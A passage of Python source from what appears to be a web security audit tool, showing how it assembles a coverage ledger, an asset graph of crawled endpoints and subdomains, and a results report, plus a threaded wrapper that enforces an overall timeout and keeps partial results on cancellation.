                "transport": {"failed_requests": client.failures, "errors": client.errors}}
    try:
        from agenticscanner.infra.coverage_ledger import CoverageLedger
        _ledger = CoverageLedger()
        _ledger.ingest_web_audit_coverage(coverage)
        if aa is not None and hasattr(aa, "detector_cells"):
            _ledger.ingest_detector_cells(aa.detector_cells)
        coverage_ledger = _ledger.to_dict()
    except Exception:
        coverage_ledger = {"summary": {}, "cells": []}
    try:
        from agenticscanner.infra.asset_graph import AssetGraph, is_subdomain_of, normalize_hostname
        _ag = AssetGraph()
        _root_host = normalize_hostname(seed)
        if _root_host:
            _root_node = _ag.upsert("root_domain", _root_host, source="web_audit")
            _app_node = _ag.upsert("app", seed, parent_id=_root_node.node_id, source="web_audit")
            for _u in discovered[:200]:
                _ag.upsert("endpoint", _u, parent_id=_app_node.node_id, source="crawl")
            # Merge endpoints & hosts discovered during JS/deobfuscation analysis (A1)
            for _ep in sorted(_js_discovered.get("endpoints", ()))[:100]:
                _full_ep = _url.urljoin(seed, _ep)
                if _full_ep not in discovered:
                    discovered.append(_full_ep)
                _ag.upsert("endpoint", _full_ep, parent_id=_app_node.node_id, source="js_analysis")
            for _h in sorted(_js_discovered.get("hosts", ()))[:50]:
                _nh = normalize_hostname(_h)
                if _nh and _nh != _root_host and is_subdomain_of(_nh, _root_host):
                    _ag.upsert("subdomain", _nh, parent_id=_root_node.node_id, source="js_analysis")
        asset_graph = _ag.to_dict()
    except Exception:
        asset_graph = {"summary": {}, "nodes": []}
    result = {"seed": seed, "pages": pages, "insertion_points": len(points), "coverage": coverage,
              "coverage_ledger": coverage_ledger, "asset_graph": asset_graph,
              "waf_feedback": client.waf_summary(),
              "_identity_operations": [{"url": request.url, "method": request.method,
                                        "request_id": _hashlib.sha256(request.key().encode()).hexdigest()[:20],
                                        "headers": dict(request.headers or {}), "body": request.body,
                                        "observed": request.key() in sm.responses} for request in sm.requests],
              "incomplete": incomplete, "authentication": authentication, "discovered": discovered,
              "findings": [f.to_dict() for f in fl]}
    if cancelled:
        result["error"] = "web_audit cancelled before completion; partial results retained"
    return result


def run_web_audit_sync(seed: str, overall_timeout: Optional[float] = None, **kwargs) -> dict:
    """Blocking wrapper with a bounded wall clock and cooperative task cancellation.

    The audit runs in a dedicated thread/event loop so it also works when the caller already owns an
    event loop. A per-request timeout alone cannot bound the total crawl + detector + advanced-module
    work. WEB_AUDIT_MAX_SECONDS defaults to 900; zero disables the overall bound for explicit offline
    use. On expiry the task is cancelled so its ``finally`` block can close the HTTP client.
    """
    import threading
    box: dict = {}

    if overall_timeout is None:
        overall_timeout = float(os.getenv("WEB_AUDIT_MAX_SECONDS", "900"))
    overall_timeout = max(0.0, float(overall_timeout))

    def _runner():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            task = loop.create_task(run_web_audit(seed, **kwargs))
            box["loop"] = loop
            box["task"] = task
            box["data"] = loop.run_until_complete(task)
        except asyncio.CancelledError:
            box["cancelled"] = True
        except Exception as e:  # noqa: BLE001
            box["error"] = f"{type(e).__name__}: {e}"
        finally:
            loop.close()

    t = threading.Thread(target=_runner, daemon=True)
    t.start()
    t.join(overall_timeout if overall_timeout > 0 else None)
    timed_out = t.is_alive()
    if timed_out:
        loop, task = box.get("loop"), box.get("task")
        if loop is not None and task is not None:
            loop.call_soon_threadsafe(task.cancel)
        # run_web_audit catches this cancellation and returns its partial report after
        # closing the client. Give that cleanup path a short, bounded grace period.
        t.join(5)

    data = box.get("data")
    if timed_out:
        timeout_error = f"web_audit timed out after {overall_timeout:g}s"
        if isinstance(data, dict):
            data["incomplete"] = True
            coverage = data.setdefault("coverage", {})
            if isinstance(coverage, dict):
                coverage["status"] = "incomplete"
            data["error"] = timeout_error + "; partial results retained"
            return data
        return {"seed": seed, "pages": 0, "insertion_points": 0, "findings": [],
                "incomplete": True, "coverage": {"status": "incomplete"},
                "error": timeout_error}
    if "error" in box:
        return {"seed": seed, "pages": 0, "insertion_points": 0, "findings": [],
                "incomplete": True, "coverage": {"status": "incomplete"}, "error": box["error"]}
    return data if isinstance(data, dict) else {
        "seed": seed, "pages": 0, "insertion_points": 0, "findings": [],
        "incomplete": True, "coverage": {"status": "incomplete"},
        "error": "web_audit worker ended without a result",
    }
